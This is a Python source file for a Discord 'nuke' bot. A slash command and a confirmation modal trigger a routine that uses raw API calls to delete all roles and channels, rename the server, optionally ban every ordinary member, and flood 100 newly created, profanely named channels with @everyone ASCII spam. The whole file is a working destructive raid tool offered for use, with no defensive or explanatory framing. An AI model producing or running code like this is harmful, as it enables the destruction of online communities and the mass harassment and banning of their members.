import os
import asyncio
import aiohttp
import discord
from discord import app_commands
from discord.ext import commands

DEFAULT_SPAM = """|| @everyone @here || 
⢠⣤⣤⠀⠀⠀⠀⠀⢠⣤⣤⠀⠀⢠⣤⣤⣤⣤⣤⣤⣤⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⠰⣿⣿⡟⠛⠛⠛⢿⣿⣷⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⠸⣿⣿⡇⠀⠀⠀⠀⣿⣿⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⢘⣿⣿⡇⠀⠀⣀⣠⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⡄⠀⠀⠀⠀⣼⣿⡿⠀⠀⢨⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⢻⣿⣿⣦⣤⣤⣾⣿⣿⠃⠀⠀⠰⣿⣿⡇⠀⠀⠙⣿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠉⠛⠛⠿⣟⣛⣋⠀⠀⠀⠀⠘⠛⠛⠃⠀⠀⠀⠈⠛⠛⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢀⣤⣶⣿⣿⣿⣶⣶⣤⡀⠀⠀⠀⠀⠀⣰⣶⣶⣦⠀⠀⠀⠀⠐⣶⣶⣆⠀⠀⠀⠀⢠⣶⣶⠆
⠀⠀⣴⣿⣿⠟⠉⠉⠉⠉⠻⠟⠁⠀⠀⠀⠀⣰⣿⡿⢿⣿⣆⠀⠀⠀⠀⠘⢿⣿⣦⠀⠀⣠⣿⣿⠃⠀
⠀⢸⣿⣿⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⠃⠈⣿⣿⡆⠀⠀⠀⠀⠈⢿⣿⣷⣰⣿⡿⠁⠀⠀
⠀⢸⣿⣿⡆⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⢠⣿⣿⣃⣀⣀⣸⣿⣿⡆⠀⠀⠀⠀⠀⠻⣿⣿⡟⠁⠀⠀⠀
⠀⠀⢻⣿⣿⡄⠀⠀⠀⠀⣿⣿⡇⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀
⠀⠀⠈⠻⢿⣿⣿⣶⣾⣿⣿⡿⠇⠀⣼⣿⡟⠀⠀⠀⠀⠀⠀⢻⣿⣷⡀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠉⠉⠉⠉⠀⠀⠀⠈⠉⠉⠁⠀⠀⠀⠀⠀⠀⠈⠉⠉⠁⠀⠀⠀⠀⠉⠉⠁⠀⠀⠀⠀"""

class NukeModal(discord.ui.Modal, title="Confirm Nuke"):
    confirm = discord.ui.TextInput(label="Type YES", placeholder="YES", required=True, max_length=3)
    ban = discord.ui.TextInput(label="Ban members? (yes/no)", placeholder="yes", required=True, max_length=3)
    custom_msg = discord.ui.TextInput(
        label="Spam Message (Optional)",
        placeholder="Leave blank for default ASCII",
        required=False,
        style=discord.TextStyle.paragraph,
        max_length=2000
    )

    def __init__(self, bot):
        super().__init__()
        self.bot = bot

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)
        
        if self.confirm.value.upper() != "YES":
            return
        
        ban_enabled = self.ban.value.lower() == "yes"
        spam_text = self.custom_msg.value if self.custom_msg.value.strip() else DEFAULT_SPAM
        
        await self.bot.run_nuke(interaction, ban_enabled, spam_text)

class NukeStartView(discord.ui.View):
    def __init__(self, bot, author):
        super().__init__(timeout=60)
        self.bot = bot
        self.author = author

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        return interaction.user.id == self.author.id

    @discord.ui.button(label="Confirm", style=discord.ButtonStyle.danger)
    async def open_form(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(NukeModal(self.bot))

class NukeBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.all()
        super().__init__(command_prefix="!", intents=intents)

    async def setup_hook(self):
        await self.tree.sync()

    async def on_ready(self):
        print(f"[*] Logged in as {self.user}")

    async def run_nuke(self, interaction: discord.Interaction, ban_enabled: bool, spam_text: str):
        guild = interaction.guild
        author_id = interaction.user.id
        bot_id = self.user.id
        owner_id = guild.owner_id

        counts = {"banned": 0, "channels": 0, "roles": 0, "created": 0}

        async with aiohttp.ClientSession() as session:
            headers = {
                "Authorization": f"Bot {self.http.token}",
                "Content-Type": "application/json"
            }
            
            # 1. DELETE ROLES (RAW)
            async def delete_role_raw(r_id):
                try:
                    async with session.delete(f"https://discord.com/api/v10/guilds/{guild.id}/roles/{r_id}", headers=headers) as resp:
                        if resp.status == 204:
                            counts["roles"] += 1
                except: pass
            
            role_tasks = [delete_role_raw(r.id) for r in guild.roles if not r.is_default() and not r.managed]
            await asyncio.gather(*role_tasks)

            # 2. RENAME SERVER (RAW)
            try:
                await session.patch(f"https://discord.com/api/v10/guilds/{guild.id}", headers=headers, json={"name": "bye"})
            except: pass

            # 3. DELETE CHANNELS (RAW)
            async def delete_channel_raw(ch_id):
                try:
                    async with session.delete(f"https://discord.com/api/v10/channels/{ch_id}", headers=headers) as resp:
                        if resp.status == 200:
                            counts["channels"] += 1
                except: pass
            
            channel_tasks = [delete_channel_raw(c.id) for c in guild.channels]
            await asyncio.gather(*channel_tasks)

            # 4. BAN MEMBERS (RAW)
            if ban_enabled:
                async def ban_member_raw(m_id):
                    try:
                        async with session.put(f"https://discord.com/api/v10/guilds/{guild.id}/bans/{m_id}", headers=headers) as resp:
                            if resp.status in (201, 204):
                                counts["banned"] += 1
                    except: pass
                
                ban_tasks = [ban_member_raw(m.id) for m in guild.members if m.id not in (bot_id, author_id, owner_id) and not m.bot]
                await asyncio.gather(*ban_tasks)

            # 5. SPAM CHANNELS (RAW)
            payload = {
                "content": spam_text,
                "allowed_mentions": {"parse": ["everyone", "here"]}
            }
            
            async def create_and_spam(_i):
                try:
                    async with session.post(f"https://discord.com/api/v10/guilds/{guild.id}/channels", headers=headers, json={"name": "𝐅𝐔𝐂𝐊𝐄𝐃-𝐁𝐘-𝐋𝐄𝐌𝐎𝐍", "type": 0}) as resp:
                        if resp.status == 201:
                            data = await resp.json()
                            ch_id = data["id"]
                            
                            await asyncio.sleep(0.1) # 100ms for gateway
                            
                            for _ in range(10):
                                await session.post(f"https://discord.com/api/v10/channels/{ch_id}/messages", headers=headers, json=payload)
                            counts["created"] += 1
                except: pass

            # Fire 100 channels all at once
            await asyncio.gather(*(create_and_spam(i) for i in range(100)))

        # 6. REPORT
        try:
            await interaction.followup.send(
                f"☢️ **COMPLETE**\nbanned: {counts['banned']}\ndeleted: {counts['channels']} ch · {counts['roles']} roles\ncreated: {counts['created']} channels",
                ephemeral=True
            )
        except: pass

bot = NukeBot()

@bot.tree.command(name="nuke", description="Wipe the server")
@commands.has_permissions(administrator=True)
async def nuke_cmd(interaction: discord.Interaction):
    await interaction.response.defer(ephemeral=True)
    
    embed = discord.Embed(
        title="☢️ Confirm", 
        description="Wipe this server?",
        color=discord.Color.dark_gray()
    )
    view = NukeStartView(bot, interaction.user)
    
    await interaction.followup.send(embed=embed, view=view, ephemeral=True)

if __name__ == "__main__":
    bot.run(os.environ["DISCORD_TOKEN"])
